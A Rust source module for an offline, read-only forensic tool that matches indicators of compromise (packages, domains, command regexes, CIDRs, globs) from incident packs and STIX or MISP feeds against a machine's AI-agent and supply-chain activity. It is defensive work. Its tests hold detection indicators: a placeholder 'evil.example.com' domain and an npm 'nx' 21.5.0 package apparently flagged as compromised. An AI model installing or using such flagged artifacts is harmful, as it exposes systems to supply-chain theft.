//! Port of `.upstream/internal/ioc` (ioc.go, feeds.go, hunt.go, findings.go,
//! decoys.go, lockfile.go).
//!
//! Answers "was this machine hit by X?" for named AI-agent and
//! developer-supply-chain incidents. Matching is offline and read-only;
//! nothing is resolved, fetched or executed.
//!
//! Evidence discipline: a hit says WHERE the indicator was seen, because
//! that decides what it proves. A command the agent ran is OBSERVED; the
//! same string in a tool's output was SEEN_IN_OUTPUT; in a user's question
//! or the model's prose it is only MENTIONED (an analyst asking the agent
//! about the incident is not the incident).
//!
//! Differences from the Go original, by design:
//! * `parse` takes `&str` and returns `Result<(Vec<Incident>, usize), String>`
//!   (Go: `([]Incident, int, error)`).
//! * `hunt` takes local [`Inputs`] (events, packages, extensions, log
//!   records, a directory to walk) instead of the Go `schema.Event` /
//!   `endpoint.Record` / `casepkg` types, whose Rust ports do not yet carry
//!   the fields hunt needs. The collected-artifact (manifest/store) surface
//!   and the raw-transcript scan are deferred: there is no Rust casepkg
//!   store to read from yet, so `Inputs::raw_transcripts` is accepted but
//!   currently has no effect.
//! * `load_decoys` parses a CSV string; `load_decoys_file` reads a file.
//! * `embedded` / `embedded_opt_in` read the upstream pack files via
//!   `include_str!` rather than Go `//go:embed`.

mod decoys;
mod feeds;
mod findings;
mod hunt;

pub use decoys::{load_decoys, load_decoys_file};
pub use feeds::{parse_misp, parse_stix};
pub use findings::{findings, Finding};
pub use hunt::{
    hunt_incidents as hunt, EventInput, ExtRef, Hit, Inputs, LogRecord, PkgRef, Verdict,
    LOG_SURFACE,
};

use agentdfir_sanitize::terminal;
use serde::{Deserialize, Serialize};
use std::collections::HashMap;
use std::net::{IpAddr, Ipv4Addr};
use std::path::Path;
use std::time::{SystemTime, UNIX_EPOCH};

/// Indicator kinds.
pub const KIND_PACKAGE: &str = "package";
pub const KIND_DOMAIN: &str = "domain";
pub const KIND_URL: &str = "url";
pub const KIND_PATH: &str = "path";
pub const KIND_SHA256: &str = "sha256";
pub const KIND_REPO_NAME: &str = "repo_name";
pub const KIND_STRING: &str = "string";
pub const KIND_COMMAND_REGEX: &str = "command_regex";
pub const KIND_VSCODE_EXTENSION: &str = "vscode_extension";
pub const KIND_MD5: &str = "md5";
pub const KIND_FIELD: &str = "field";
pub const KIND_CIDR: &str = "cidr";
pub const KIND_GLOB: &str = "glob";
pub const KIND_FAVICON: &str = "favicon_mmh3";
pub const KIND_PORT: &str = "port";

/// Where an indicator was seen.
pub const WHERE_OBSERVED: &str = "OBSERVED";
pub const WHERE_OUTPUT: &str = "SEEN_IN_OUTPUT";
pub const WHERE_MENTIONED: &str = "MENTIONED";

/// Limits for untrusted feeds.
pub const MAX_FILE_BYTES: u64 = 16 << 20;
pub const MAX_INDICATORS: usize = 50_000;
pub const MAX_REGEX_LEN: usize = 1024;
pub const MIN_STRING_LEN: usize = 8;

/// Per-kind record-field skip rule for decoy indicators (decoys.rs).
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub enum SkipKind {
    #[default]
    None,
    /// entra_object: reads (`_Get`/`_List`) are not changes.
    EntraObject,
    /// aws_iam_user: IAM reads are not changes.
    AwsIamUser,
    /// azure_keyvault: Vault* calls come from Azure itself; Authentication
    /// is the 401 challenge every client gets first.
    KeyVault,
    /// azure_storage: only key listing, key rotation and SAS creation on
    /// the activity log touch a storage decoy.
    StorageOps,
    /// azure_sql / sql_login: only database authentication (DBAF/DBAS).
    SqlLogin,
    /// m365_document: the upload is the planting.
    M365Document,
    /// decoy_file_path / decoy_file_audit_key: antivirus and the search
    /// indexer open every file.
    Scanner,
}

/// One observable.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Indicator {
    pub kind: String,
    pub value: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub ecosystem: String,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub versions: Vec<String>,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub from_version: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub below_version: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub confidence: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub note: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub file_name: String,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub fields: Vec<String>,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub source: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub review_by: String,
    // Runtime state, set by `validate` (Go: unexported fields).
    #[serde(skip)]
    pub(crate) low: String,
    #[serde(skip)]
    pub(crate) regex: Option<regex::Regex>,
    #[serde(skip)]
    pub(crate) cidr: Option<(IpAddr, u32)>,
    #[serde(skip)]
    pub(crate) children: bool,
    #[serde(skip)]
    pub(crate) planter: String,
    #[serde(skip)]
    pub(crate) planted_at: Option<i64>,
    #[serde(skip)]
    pub(crate) after_planting: bool,
    #[serde(skip)]
    pub(crate) skip: SkipKind,
}

impl Default for Indicator {
    fn default() -> Self {
        Self {
            kind: String::new(),
            value: String::new(),
            ecosystem: String::new(),
            versions: Vec::new(),
            from_version: String::new(),
            below_version: String::new(),
            confidence: String::new(),
            note: String::new(),
            file_name: String::new(),
            fields: Vec::new(),
            source: String::new(),
            review_by: String::new(),
            low: String::new(),
            regex: None,
            cidr: None,
            children: false,
            planter: String::new(),
            planted_at: None,
            after_planting: false,
            skip: SkipKind::None,
        }
    }
}

impl Indicator {
    /// Normalizes the indicator; `Ok(false)` drops it (too weak to match
    /// safely), `Err` rejects the whole feed (malformed).
    pub fn validate(&mut self) -> Result<bool, String> {
        self.kind = self.kind.trim().to_lowercase();
        self.value = refang(self.value.trim());
        if self.confidence.is_empty() {
            self.confidence = "high".to_string();
        }
        if self.value.is_empty() {
            return Ok(false);
        }
        match self.kind.as_str() {
            KIND_DOMAIN => {
                self.value = self.value.trim_end_matches('.').to_lowercase();
                Ok(self.value.contains('.') || self.value.contains(':'))
            }
            KIND_URL => {
                let mut v = self.value.to_lowercase();
                v = v.strip_prefix("https://").unwrap_or(&v).to_string();
                v = v.strip_prefix("http://").unwrap_or(&v).to_string();
                self.value = v;
                Ok(self.value.len() >= MIN_STRING_LEN)
            }
            KIND_PACKAGE => {
                if self.ecosystem.is_empty() {
                    self.ecosystem = "npm".to_string();
                }
                self.value = self.value.to_lowercase();
                Ok(true)
            }
            KIND_VSCODE_EXTENSION => {
                self.value = self.value.to_lowercase();
                Ok(self.value.contains('.') && !self.value.contains([' ', '/', '\\', '@']))
            }
            KIND_SHA256 => {
                self.value = self.value.to_lowercase();
                Ok(self.value.len() == 64)
            }
            KIND_MD5 => {
                self.value = self.value.to_lowercase();
                Ok(self.value.len() == 32
                    && self
                        .value
                        .bytes()
                        .all(|b| b.is_ascii_hexdigit() && !b.is_ascii_uppercase()))
            }
            KIND_FIELD => {
                if self.fields.is_empty() {
                    return Err(format!("field indicator {:?} names no fields", self.value));
                }
                self.low = self.value.to_lowercase();
                Ok(true)
            }
            KIND_CIDR => {
                let (addr, bits) = parse_prefix(&self.value)
                    .ok_or_else(|| format!("cidr {:?}: invalid prefix", self.value))?;
                self.cidr = Some((addr, bits));
                Ok(true)
            }
            KIND_GLOB => {
                self.low = self.value.replace('\\', "/").to_lowercase();
                if glob_pattern_valid(&self.low) {
                    Ok(true)
                } else {
                    Err(format!("glob {:?}: invalid pattern", self.value))
                }
            }
            KIND_FAVICON => Ok(self.value.parse::<i32>().is_ok()),
            KIND_PORT => {
                self.confidence = "low".to_string(); // context only
                match port_range(&self.value) {
                    Some((lo, hi)) => Ok(lo <= hi),
                    None => Ok(false),
                }
            }
            KIND_PATH | KIND_REPO_NAME => {
                self.low = self.value.to_lowercase();
                Ok(self.value.len() >= 6)
            }
            KIND_STRING => {
                self.low = self.value.to_lowercase();
                Ok(self.value.len() >= MIN_STRING_LEN)
            }
            KIND_COMMAND_REGEX => {
                if self.value.len() > MAX_REGEX_LEN {
                    return Err(format!("command_regex longer than {MAX_REGEX_LEN} bytes"));
                }
                match regex::Regex::new(&format!("(?i){}", self.value)) {
                    Ok(re) => {
                        self.regex = Some(re);
                        Ok(true)
                    }
                    Err(e) => Err(format!("command_regex {:?}: {e}", self.value)),
                }
            }
            _ => Ok(false),
        }
    }

    /// Severity of a hit on this indicator, by where it was seen.
    pub fn severity(&self, where_: &str) -> &'static str {
        let sev = match self.confidence.as_str() {
            "medium" => "HIGH",
            "low" => "MEDIUM",
            _ => "CRITICAL",
        };
        if where_ == WHERE_OUTPUT {
            downgrade(sev)
        } else {
            sev
        }
    }

    /// Whether `name@version` is covered by a package indicator.
    /// `version` may be empty (unknown): then only indicators without a
    /// version constraint match.
    pub fn match_package(&self, eco: &str, name: &str, version: &str) -> bool {
        if self.kind != KIND_PACKAGE || !self.value.eq_ignore_ascii_case(name) {
            return false;
        }
        if !eco.is_empty()
            && !self.ecosystem.is_empty()
            && !eco.eq_ignore_ascii_case(&self.ecosystem)
        {
            return false;
        }
        let version = version.trim().strip_prefix('v').unwrap_or(version.trim());
        if self.versions.is_empty() && self.from_version.is_empty() && self.below_version.is_empty()
        {
            return true;
        }
        if version.is_empty() {
            return false;
        }
        if self.versions.iter().any(|v| v == version) {
            return true;
        }
        if !self.below_version.is_empty() && compare_versions(version, &self.below_version).is_lt()
        {
            return true;
        }
        !self.from_version.is_empty() && !compare_versions(version, &self.from_version).is_lt()
    }

    /// Whether an installed editor extension `id@version` is covered.
    pub fn match_extension(&self, id: &str, version: &str) -> bool {
        if self.kind != KIND_VSCODE_EXTENSION || !self.value.eq_ignore_ascii_case(id) {
            return false;
        }
        let mut pkg = self.clone();
        pkg.kind = KIND_PACKAGE.to_string();
        pkg.ecosystem = String::new();
        pkg.match_package("", id, version)
    }

    /// Whether a destination host is the indicator domain or under it.
    pub fn match_host(&self, host: &str) -> bool {
        if self.kind != KIND_DOMAIN {
            return false;
        }
        let mut h = host.trim_end_matches('.').to_lowercase();
        if let Some(i) = h.rfind(':') {
            if i > 0 && !h.contains(']') && h.matches(':').count() == 1 {
                h.truncate(i);
            }
        }
        h == self.value || h.ends_with(&format!(".{}", self.value))
    }

    /// Whether a literal-kind indicator occurs in lowercased text (the
    /// caller lowercases once for all indicators).
    pub fn match_text(&self, lower: &str) -> bool {
        match self.kind.as_str() {
            KIND_DOMAIN => domain_in_text(lower, &self.value),
            KIND_URL | KIND_PATH | KIND_REPO_NAME | KIND_STRING => {
                let v = if self.low.is_empty() {
                    self.value.to_lowercase()
                } else {
                    self.low.clone()
                };
                lower.contains(&v)
            }
            KIND_COMMAND_REGEX => self.regex.as_ref().is_some_and(|re| re.is_match(lower)),
            _ => false,
        }
    }

    /// Renders the indicator for output.
    pub fn label(&self) -> String {
        match self.kind.as_str() {
            KIND_PACKAGE => {
                let v = version_suffix(self);
                format!("{}:{}{v}", self.ecosystem, self.value)
            }
            KIND_VSCODE_EXTENSION => {
                let v = version_suffix(self);
                format!("{}:{}{v}", self.kind, self.value)
            }
            KIND_FIELD => format!("{}:{}={}", self.kind, self.fields.join("|"), self.value),
            _ => format!("{}:{}", self.kind, self.value),
        }
    }
}

fn version_suffix(ind: &Indicator) -> String {
    if !ind.versions.is_empty() {
        format!("@{}", ind.versions.join("|"))
    } else if !ind.from_version.is_empty() {
        format!("@>={}", ind.from_version)
    } else if !ind.below_version.is_empty() {
        format!("@<{}", ind.below_version)
    } else {
        String::new()
    }
}

fn downgrade(s: &str) -> &'static str {
    match s {
        "CRITICAL" => "HIGH",
        "HIGH" => "MEDIUM",
        _ => "LOW",
    }
}

/// Parses "N" or "N-M" (1-65535).
pub fn port_range(v: &str) -> Option<(i64, i64)> {
    let (a, b) = match v.split_once('-') {
        Some((a, b)) => (a, Some(b)),
        None => (v, None),
    };
    let lo: i64 = a.parse().ok()?;
    let hi: i64 = b.map(|x| x.parse()).transpose().ok()?.unwrap_or(lo);
    if (1..=65535).contains(&lo) && (1..=65535).contains(&hi) {
        Some((lo, hi))
    } else {
        None
    }
}

/// Undoes the defanging threat reports use: hxxp, [.], (.), [:].
pub fn refang(s: &str) -> String {
    s.replace("[.]", ".")
        .replace("(.)", ".")
        .replace("{.}", ".")
        .replace("[dot]", ".")
        .replace("[:]", ":")
        .replace("hxxps", "https")
        .replace("hxxp", "http")
        .replace("[at]", "@")
        .replace("[@]", "@")
}

/// Compares dotted numeric versions; pre-release suffixes sort as their
/// base version.
pub fn compare_versions(a: &str, b: &str) -> std::cmp::Ordering {
    let pa: Vec<&str> = cut_version(a).split('.').collect();
    let pb: Vec<&str> = cut_version(b).split('.').collect();
    for i in 0..pa.len().max(pb.len()) {
        let x: i64 = pa.get(i).and_then(|s| s.parse().ok()).unwrap_or(0);
        let y: i64 = pb.get(i).and_then(|s| s.parse().ok()).unwrap_or(0);
        if x != y {
            return x.cmp(&y);
        }
    }
    std::cmp::Ordering::Equal
}

fn cut_version(v: &str) -> &str {
    match v.find(['-', '+']) {
        Some(i) => &v[..i],
        None => v,
    }
}

fn label_char(c: u8) -> bool {
    c.is_ascii_lowercase() || c.is_ascii_digit() || c == b'-' || c == b'_'
}

/// Domain boundary scan: a subdomain's "." is a boundary, but a longer
/// label glued on either side is not.
fn domain_in_text(lower: &str, v: &str) -> bool {
    let bytes = lower.as_bytes();
    let mut off = 0;
    while let Some(rel) = lower[off..].find(v) {
        let i = off + rel;
        let end = i + v.len();
        let before = i == 0 || !label_char(bytes[i - 1]);
        let after = end == bytes.len()
            || (!label_char(bytes[end]) && bytes[end] != b'.')
            || (bytes[end] == b'.' && (end + 1 == bytes.len() || !label_char(bytes[end + 1])));
        if before && after {
            return true;
        }
        off = i + 1;
    }
    false
}

/// Parses an IPv4/IPv6 prefix, returning the masked network address and
/// prefix length in bits.
pub fn parse_prefix(v: &str) -> Option<(IpAddr, u32)> {
    let (addr_s, bits_s) = v.split_once('/')?;
    let addr: IpAddr = addr_s.parse().ok()?;
    let bits: u32 = bits_s.parse().ok()?;
    let max = match addr {
        IpAddr::V4(_) => 32,
        IpAddr::V6(_) => 128,
    };
    if bits > max {
        return None;
    }
    let mask = if bits == 0 {
        0u128
    } else {
        u128::MAX << (128 - bits)
    };
    let masked = match addr {
        IpAddr::V4(a) => {
            let mask = if bits == 0 {
                0
            } else {
                u32::MAX << (32 - bits)
            };
            IpAddr::V4(std::net::Ipv4Addr::from(u32::from(a) & mask))
        }
        IpAddr::V6(a) => IpAddr::V6(std::net::Ipv6Addr::from(u128::from(a) & mask)),
    };
    Some((masked, bits))
}

/// Whether `addr` is inside the parsed prefix (IPv4-mapped IPv6 unmapped).
pub fn is_ipv4_mapped(a: std::net::Ipv6Addr) -> bool {
    let s = a.segments();
    s[0..5] == [0, 0, 0, 0, 0] && s[5] == 0xffff
}

pub fn cidr_contains(prefix: &(IpAddr, u32), addr: IpAddr) -> bool {
    let (net, bits) = *prefix;
    let addr = match addr {
        IpAddr::V6(a) if is_ipv4_mapped(a) => IpAddr::V4(Ipv4Addr::new(
            (a.segments()[6] >> 8) as u8,
            (a.segments()[6] & 0xff) as u8,
            (a.segments()[7] >> 8) as u8,
            (a.segments()[7] & 0xff) as u8,
        )),
        a => a,
    };
    match (net, addr) {
        (IpAddr::V4(n), IpAddr::V4(a)) => {
            let mask = if bits == 0 {
                0
            } else {
                u32::MAX << (32 - bits)
            };
            u32::from(a) & mask == u32::from(n) & mask
        }
        (IpAddr::V6(n), IpAddr::V6(a)) => {
            let mask = if bits == 0 {
                0
            } else {
                u128::MAX << (128 - bits)
            };
            u128::from(a) & mask == u128::from(n) & mask
        }
        _ => false,
    }
}

/// One named incident and its indicators.
#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct Incident {
    pub id: String,
    #[serde(default)]
    pub title: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub summary: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub first_seen: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub last_seen: String,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub sources: Vec<String>,
    #[serde(default)]
    pub indicators: Vec<Indicator>,
    #[serde(skip)]
    pub origin: String,
    /// Indicators skipped because their `review_by` date has passed.
    #[serde(skip)]
    pub stale: usize,
}

/// A file of incidents.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Pack {
    #[serde(default)]
    pub pack: String,
    #[serde(default)]
    pub version: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub note: String,
    #[serde(default)]
    pub incidents: Vec<Incident>,
}

/// Detects the format and returns validated incidents. Returns the incidents
/// and the number of indicators skipped (stale or unsupported).
pub fn parse(text: &str, origin: &str) -> Result<(Vec<Incident>, usize), String> {
    let probe: serde_json::Value =
        serde_json::from_str(text).map_err(|e| format!("not JSON: {e}"))?;
    let obj = probe
        .as_object()
        .ok_or_else(|| "not JSON: expected an object".to_string())?;
    let (mut incs, mut skipped) = if obj.contains_key("incidents") {
        let pack: Pack = serde_json::from_value(probe).map_err(|e| e.to_string())?;
        (pack.incidents, 0)
    } else if obj.get("type").and_then(|v| v.as_str()) == Some("bundle") {
        feeds::parse_stix(text, origin)?
    } else if obj.contains_key("Event") || obj.contains_key("response") {
        feeds::parse_misp(text, origin)?
    } else {
        return Err("unrecognised IOC format (want an agentdfir incident pack, a STIX 2.1 bundle or a MISP event)".to_string());
    };
    let today = today_utc();
    let mut total = 0usize;
    for inc in &mut incs {
        inc.origin = origin.to_string();
        inc.title = terminal(&inc.title);
        inc.summary = terminal(&inc.summary);
        if inc.id.is_empty() {
            return Err("incident without id".to_string());
        }
        let mut keep = Vec::new();
        for mut ind in std::mem::take(&mut inc.indicators) {
            if !ind.review_by.is_empty() {
                if !valid_date(&ind.review_by) {
                    return Err(format!(
                        "incident {}: review_by {:?} is not YYYY-MM-DD",
                        inc.id, ind.review_by
                    ));
                }
                if ind.review_by.as_str() < today.as_str() {
                    inc.stale += 1;
                    skipped += 1;
                    continue;
                }
            }
            match ind.validate() {
                Ok(true) => {
                    total += 1;
                    if total > MAX_INDICATORS {
                        return Err(format!("more than {MAX_INDICATORS} indicators"));
                    }
                    keep.push(ind);
                }
                Ok(false) => skipped += 1,
                Err(e) => return Err(format!("incident {}: {e}", inc.id)),
            }
        }
        inc.indicators = keep;
    }
    Ok((incs, skipped))
}

/// Reads an incident pack, a STIX 2.1 bundle or a MISP event from a file.
/// Returns the incidents and the number of skipped indicators.
pub fn load_file(path: &Path) -> Result<(Vec<Incident>, usize), String> {
    let meta = std::fs::metadata(path).map_err(|e| format!("{}: {e}", path.display()))?;
    if meta.len() > MAX_FILE_BYTES {
        return Err(format!(
            "{}: {} bytes exceeds the {}-byte limit for IOC feeds",
            path.display(),
            meta.len(),
            MAX_FILE_BYTES
        ));
    }
    let text = std::fs::read_to_string(path).map_err(|e| format!("{}: {e}", path.display()))?;
    parse(&text, &path.display().to_string())
}

/// Returns the incidents named by `ids` ("all" or empty = every one).
/// With a repeated id, the later entry wins.
pub fn select(all: &[Incident], ids: &[&str]) -> Result<Vec<Incident>, String> {
    if ids.is_empty() || (ids.len() == 1 && ids[0] == "all") {
        return Ok(all.to_vec());
    }
    let mut by: HashMap<&str, &Incident> = HashMap::new();
    for inc in all {
        by.insert(&inc.id, inc);
    }
    let mut out = Vec::new();
    for id in ids {
        match by.get(id) {
            Some(inc) => out.push((*inc).clone()),
            None => {
                let mut known: Vec<&str> = by.keys().copied().collect();
                known.sort_unstable();
                return Err(format!(
                    "unknown incident {id:?} (known: {})",
                    known.join(", ")
                ));
            }
        }
    }
    Ok(out)
}

/// Incidents shipped with the binary (the default set).
pub fn embedded() -> Result<Vec<Incident>, String> {
    let (incs, _) = parse(
        include_str!("../../../.upstream/internal/ioc/packs/incidents.json"),
        "embedded:incidents.json",
    )?;
    Ok(incs)
}

/// Incidents that run only when named (opt-in pack).
pub fn embedded_opt_in() -> Result<Vec<Incident>, String> {
    let (incs, _) = parse(
        include_str!("../../../.upstream/internal/ioc/optin/threatdefence-iocs.json"),
        "embedded-optin:threatdefence-iocs.json",
    )?;
    Ok(incs)
}

/// Returns the incidents named by `ids`. With no ids (or "all") it is the
/// default set, embedded plus `extra`. Naming ids also reaches the opt-in
/// pack. `extra` goes last so that, with a repeated id, the user's file wins.
pub fn for_selection(extra: &[Incident], ids: &[&str]) -> Result<Vec<Incident>, String> {
    let mut all = embedded()?;
    if !ids.is_empty() && !(ids.len() == 1 && ids[0] == "all") {
        all.extend(embedded_opt_in()?);
    }
    let mut combined = all;
    combined.extend(extra.iter().cloned());
    select(&combined, ids)
}

/// A slash-free fragment ending in `-` or `_` names a file prefix, not an
/// exact file name.
pub fn is_prefix_frag(f: &str) -> bool {
    !f.contains('/') && (f.ends_with('-') || f.ends_with('_'))
}

/// Whether a path's basename matches a path fragment.
pub fn path_match(p: &str, frag: &str) -> bool {
    let p = p.replace('\\', "/").to_lowercase();
    let f = frag.to_lowercase();
    if f.contains('/') {
        return p.contains(f.trim_end_matches('/'));
    }
    if is_prefix_frag(&f) {
        return path_basename(&p).starts_with(&f);
    }
    path_basename(&p) == f || p.contains(&format!("/{f}/"))
}

pub fn path_basename(p: &str) -> &str {
    p.rsplit('/').next().unwrap_or(p)
}

/// Glob match: a pattern without a slash matches the file name, one with a
/// slash the whole path; case-insensitive, with `\` read as `/`.
pub fn glob_match(pattern: &str, p: &str) -> bool {
    let pat = pattern.replace('\\', "/").to_lowercase();
    let mut target = p.replace('\\', "/").to_lowercase();
    if !pat.contains('/') {
        target = path_basename(&target).to_string();
    }
    glob_match_pattern(&pat, &target)
}

/// Whether a glob pattern is well-formed (every `[...]` class closes).
pub fn glob_pattern_valid(pat: &str) -> bool {
    let chars: Vec<char> = pat.chars().collect();
    let mut i = 0;
    while i < chars.len() {
        match chars[i] {
            '\\' => i += 2,
            '[' => {
                i += 1;
                if i < chars.len() && chars[i] == '^' {
                    i += 1;
                }
                if i < chars.len() && chars[i] == ']' {
                    i += 1; // a leading ] is a literal
                }
                while i < chars.len() && chars[i] != ']' {
                    i += 1;
                }
                if i >= chars.len() {
                    return false;
                }
                i += 1;
            }
            _ => i += 1,
        }
    }
    true
}

/// `path.Match` equivalent: `*` matches any run of non-separator
/// characters, `?` one non-separator, `[...]` a character class
/// (`^` negates, ranges allowed), `\` escapes the next character.
pub fn glob_match_pattern(pat: &str, name: &str) -> bool {
    let p: Vec<char> = pat.chars().collect();
    let n: Vec<char> = name.chars().collect();
    glob_rec(&p, 0, &n, 0)
}

fn glob_rec(p: &[char], mut pi: usize, n: &[char], mut ni: usize) -> bool {
    while pi < p.len() {
        match p[pi] {
            '*' => {
                while pi < p.len() && p[pi] == '*' {
                    pi += 1;
                }
                if pi == p.len() {
                    return true;
                }
                let mut k = ni;
                loop {
                    if glob_rec(&p[pi..], 0, &n[k..], 0) {
                        return true;
                    }
                    if k >= n.len() || n[k] == '/' {
                        return false;
                    }
                    k += 1;
                }
            }
            '?' => {
                if ni >= n.len() || n[ni] == '/' {
                    return false;
                }
                pi += 1;
                ni += 1;
            }
            '[' => {
                if ni >= n.len() || n[ni] == '/' {
                    return false;
                }
                let (matched, next) = parse_class(&p[pi..]);
                if next == pi + 1 {
                    // Unterminated class: literal '['.
                    if n[ni] != '[' {
                        return false;
                    }
                    pi += 1;
                    ni += 1;
                    continue;
                }
                if !matched(n[ni]) {
                    return false;
                }
                pi = next;
                ni += 1;
            }
            '\\' if pi + 1 < p.len() => {
                if ni >= n.len() || n[ni] != p[pi + 1] {
                    return false;
                }
                pi += 2;
                ni += 1;
            }
            c => {
                if ni >= n.len() || n[ni] != c {
                    return false;
                }
                pi += 1;
                ni += 1;
            }
        }
    }
    ni == n.len()
}

/// Parses a `[...]` class starting at `p[0] == '['`. Returns the predicate
/// and the index just past the closing `]`.
fn parse_class(p: &[char]) -> (Box<dyn Fn(char) -> bool>, usize) {
    let mut i = 1;
    let negated = i < p.len() && p[i] == '^';
    if negated {
        i += 1;
    }
    let mut ranges: Vec<(char, char)> = Vec::new();
    let mut first = true;
    while i < p.len() && (first || p[i] != ']') {
        first = false;
        let lo = p[i];
        i += 1;
        if i + 1 < p.len() && p[i] == '-' && p[i + 1] != ']' {
            let hi = p[i + 1];
            ranges.push((lo, hi));
            i += 2;
        } else {
            ranges.push((lo, lo));
        }
    }
    if i >= p.len() {
        // Unterminated: treat '[' as a literal.
        return (Box::new(|c: char| c == '['), 1);
    }
    let next = i + 1;
    let pred: Box<dyn Fn(char) -> bool> = Box::new(move |c: char| {
        let inside = ranges.iter().any(|(a, b)| *a <= c && c <= *b);
        inside != negated
    });
    (pred, next)
}

/// Current UTC date as `YYYY-MM-DD`.
pub fn today_utc() -> String {
    let secs = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs() as i64)
        .unwrap_or(0);
    format_date(secs.div_euclid(86_400))
}

/// Formats a Unix day number (days since 1970-01-01) as `YYYY-MM-DD`.
pub fn format_date(days: i64) -> String {
    let (y, m, d) = civil_from_days(days);
    format!("{y:04}-{m:02}-{d:02}")
}

/// Formats a `SystemTime` as RFC 3339 UTC (`...Z`).
pub fn format_rfc3339(time: SystemTime) -> String {
    let secs = time
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs() as i64)
        .unwrap_or(0);
    let days = secs.div_euclid(86_400);
    let rem = secs.rem_euclid(86_400);
    let (y, m, d) = civil_from_days(days);
    format!(
        "{y:04}-{m:02}-{d:02}T{:02}:{:02}:{:02}Z",
        rem / 3600,
        (rem % 3600) / 60,
        rem % 60
    )
}

/// Howard Hinnant's civil-from-days algorithm.
pub fn civil_from_days(z: i64) -> (i64, u32, u32) {
    let z = z + 719_468;
    let era = z.div_euclid(146_097);
    let doe = z.rem_euclid(146_097);
    let yoe = (doe - doe / 1460 + doe / 36_524 - doe / 146_096) / 365;
    let y = yoe + era * 400;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let d = (doy - (153 * mp + 2) / 5 + 1) as u32;
    let m = if mp < 10 { mp + 3 } else { mp - 9 } as u32;
    (if m <= 2 { y + 1 } else { y }, m, d)
}

/// Parses an RFC 3339 timestamp to Unix seconds (fractional seconds
/// truncated). Returns `None` for anything else.
pub fn parse_rfc3339(s: &str) -> Option<i64> {
    let (date, rest) = s.split_once('T')?;
    let (y, m, d) = parse_date_parts(date)?;
    let (time, offset) = if let Some(stripped) = rest.strip_suffix('Z') {
        (stripped, None)
    } else {
        match rest.rsplit_once(['+', '-']) {
            Some((t, off)) if !off.is_empty() => (t, Some(off)),
            _ => (rest, None),
        }
    };
    let mut parts = time.split(':');
    let hh: i64 = parts.next()?.parse().ok()?;
    let mm: i64 = parts.next()?.parse().ok()?;
    let ss: i64 = parts.next()?.split('.').next().unwrap_or("").parse().ok()?;
    if parts.next().is_some() {
        return None;
    }
    let days = days_from_civil(y, m, d);
    let mut secs = days * 86_400 + hh * 3600 + mm * 60 + ss;
    if let Some(off) = offset {
        let sign = if off.starts_with('-') { -1 } else { 1 };
        let (oh, om) = off[1..].split_once(':')?;
        let (oh, om): (i64, i64) = (oh.parse().ok()?, om.parse().ok()?);
        secs -= sign * (oh * 3600 + om * 60);
    }
    Some(secs)
}

fn parse_date_parts(s: &str) -> Option<(i64, u32, u32)> {
    let (y, rest) = s.split_once('-')?;
    let (m, d) = rest.split_once('-')?;
    let y: i64 = y.parse().ok()?;
    let m: u32 = m.parse().ok()?;
    let d: u32 = d.parse().ok()?;
    if !(1..=12).contains(&m) || !(1..=31).contains(&d) {
        return None;
    }
    Some((y, m, d))
}

fn days_from_civil(y: i64, m: u32, d: u32) -> i64 {
    let y_adj = if m <= 2 { y - 1 } else { y };
    let era = y_adj.div_euclid(400);
    let yoe = y_adj.rem_euclid(400);
    let mp = if m > 2 { m as i64 - 3 } else { m as i64 + 9 };
    let doy = (153 * mp + 2) / 5 + d as i64 - 1;
    era * 146_097 + yoe * 365 + yoe / 4 - yoe / 100 + doy - 719_468
}

fn valid_date(s: &str) -> bool {
    parse_date_parts(s).is_some()
}

/// Legacy simple IOC shape kept from the initial Rust rewrite.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Ioc {
    pub kind: String,
    pub value: String,
    pub source: String,
}

/// Parse a STIX 2.1 bundle or a simple IOC JSON list into IOCs.
pub fn parse_iocs(text: &str) -> Vec<Ioc> {
    let Ok(value) = serde_json::from_str::<serde_json::Value>(text) else {
        return Vec::new();
    };
    let mut out = Vec::new();
    if let Some(objects) = value.get("objects").and_then(|v| v.as_array()) {
        for object in objects {
            if let Some(value) = object.get("value").and_then(|v| v.as_str()) {
                out.push(Ioc {
                    kind: object
                        .get("type")
                        .and_then(|v| v.as_str())
                        .unwrap_or("indicator")
                        .to_string(),
                    value: value.to_string(),
                    source: "stix".into(),
                });
            }
        }
    }
    if let Some(list) = value.as_array() {
        for item in list {
            if let Some(value) = item.get("value").and_then(|v| v.as_str()) {
                out.push(Ioc {
                    kind: item
                        .get("kind")
                        .and_then(|v| v.as_str())
                        .unwrap_or("ioc")
                        .to_string(),
                    value: value.to_string(),
                    source: "json".into(),
                });
            }
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parses_stix_bundle() {
        let iocs = parse_iocs(r#"{"objects":[{"type":"indicator","value":"evil.example.com"}]}"#);
        assert_eq!(iocs.len(), 1);
    }

    #[test]
    fn package_match() {
        let nx = Indicator {
            kind: KIND_PACKAGE.into(),
            value: "nx".into(),
            ecosystem: "npm".into(),
            versions: vec!["21.5.0".into()],
            ..Default::default()
        };
        assert!(nx.match_package("npm", "nx", "21.5.0"));
        assert!(!nx.match_package("npm", "nx", "21.4.0"));
        assert!(!nx.match_package("npm", "nx", ""));
